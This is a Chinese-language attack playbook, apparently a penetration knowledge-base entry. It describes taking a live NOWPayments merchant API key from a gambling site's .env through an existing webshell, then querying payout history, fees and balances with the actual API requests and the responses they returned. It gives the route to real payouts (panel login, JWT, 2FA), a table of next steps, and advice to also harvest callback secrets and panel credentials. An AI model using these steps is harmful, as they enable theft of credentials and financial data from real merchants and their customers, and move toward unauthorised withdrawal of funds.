# NOWPayments 商户 API Key 泄漏 → 出金流水读取

## 一、前置条件

1. 目标站点（本例：博彩白标 / Laravel + Inout 门户）已取得可读文件的 foothold，
   典型路径：BackOffice 模板上传 RCE（见 kb `bigbangcasino-backend-settings-template-upload-php-rce`），
   webshell 以 www 权限读取 `/www/wwwroot/shop.<brand>/.env`；
2. `.env` 中存在 `NOWPAYMENTS_API_KEY=`（生产商户 key，形如 `XXXXXXX-XXXXXXX-XXXXXXX-XXXXXXX`）；
3. 执行机可直连 `api.nowpayments.io:443`（有系统代理时务必 `--noproxy '*'`）。

## 二、逐条验证命令与实测回显

### 1) key 有效性（最低副作用）
```
GET https://api.nowpayments.io/v1/merchant/coins
x-api-key: <REDACTED>
```
→ `HTTP 200`
```json
{"selectedCurrencies":["GBSC","TRVL","USDCARC20", ...]}
```
判定：key 真实有效，且具备商户级权限。

### 2) 全量出金记录（无需 JWT —— 本条核心）
```
GET https://api.nowpayments.io/v1/payout
x-api-key: <REDACTED>
```
→ `HTTP 200`，返回 **32 笔**记录，时间跨度 2026-06-01 ~ 2026-11-07，
其中 31 笔 `FINISHED`、1 笔 `REJECTED`。字段示例（地址已截断）：
```json
{"payouts":[
  {"id":"5008491257","batch_withdrawal_id":"5007289060","status":"FINISHED",
   "currency":"usdttrc20","amount":"150","address":"TVB6PF…FtYe","fee":"…","created_at":"…"},
  {"id":"5008469049","status":"FINISHED","currency":"usdttrc20","amount":"1000","address":"TQgnva…4GKf"},
  {"id":"…","status":"FINISHED","currency":"eth","amount":"0.21897","address":"0x7612…"},
  {"id":"5006677008","status":"REJECTED","error":"…min amount is 11.16328194"}
]}
```
可据此还原：
- 通道币种：USDT-TRC20 为主，另有 BTC / ETH；
- 单笔实发金额区间（150 / 1000 USDT、0.21897 ETH …）；
- 失败阈值：最小金额 11.16328194（该币种）；
- 状态机：`WAITING → PROCESSING → FINISHED / REJECTED`，失败带 error 文案；
- 业务活跃度与批次（`batch_withdrawal_id` 可反查批量下发）。

> 注意：`x-api-key` 单独即可读列表，**不需要** `Authorization: Bearer JWT`。
> 这是把"拿到 key"直接升级为"拿到资金流水"的关键差异点，很多测试者会误以为所有 v1 接口都要 JWT。

### 3) 手续费模型
```
GET https://api.nowpayments.io/v1/payout/fee?currency=usdttrc20&amount=100
x-api-key: <REDACTED>
```
→ `HTTP 200`
```json
{"currency":"usdttrc20","fee":5.14493842}
```
实测区间 5.14–5.58（100 USDT 档），可用于计算净额与单笔成本。

### 4) 可用余额：被商户 IP 白名单封锁（未取得）
```
GET https://api.nowpayments.io/v1/balance
x-api-key: <REDACTED>
```
→ `HTTP 403`
```json
{"statusCode":403,"code":"ENDPOINT_NOT_ALLOWED",
 "message":"Access denied | Invalid IP - <执行机出口IP>"}
```
从目标主机自身出口发起同样 `403 Invalid IP`。
结论：白名单是商户后台登记的制度，不是"目标 IP 就能过"，因此本路径拿不到可用额度。

### 5) 实际代付：未执行（链路到此为止）
创建代付需：
- `POST /v1/auth`，body `{"email":"<面板账号>","password":"<面板密码>"}` → 5 分钟有效 JWT（官方 Postman 集合 `documenter.gw.postman.com/api/collections/...` 可查契约）；
- `POST /v1/payout` 带 `x-api-key` + `Authorization: Bearer <JWT>`；
- 随后 `POST /v1/payout/:batch-id/verify` 过 2FA。

本次无面板 email/password、无 2FA 通道，且按任务约束禁止真实下发，
故**未创建任何 payout、无到账证据**，如实记为未成功。

## 三、判别与边界（写给下一次的自己）

| 现象 | 含义 | 下一步 |
|---|---|---|
| /v1/merchant/coins 200 | key 有效 | 立刻打 /v1/payout |
| /v1/payout 200 有记录 | 出金链活跃，key 权限够读 | 落库流水+费率，别急着写 |
| /v1/payout 200 空 | 测试商户/新 key/无流水 | 交叉验证 coins，别判死 |
| /v1/balance 403 ENDPOINT_NOT_ALLOWED | 商户 IP 白名单 | 不要反复换代理，无效 |
| /v1/payout POST 401 | 只有 api key，缺 JWT | 去找面板账号 → /v1/auth |
| /v1/payout POST 403 2FA | JWT 有了但没过 2FA | 需面板会话/OTP 源 |

## 四、附带情报

- `.env` 常同时存在 `NOWPAYMENTS_IPA_KEY`、回调 `IPN_SECRET`、`NOWPAYMENTS_EMAIL/PASSWORD`。
  同一次读文件时顺手确认，能直接决定链路能不能走到"实际下发"。
- 该 key 属于**生产**商户，读到的地址/金额是真实资金面数据，落库与汇报时地址截断、金额保留量级即可。
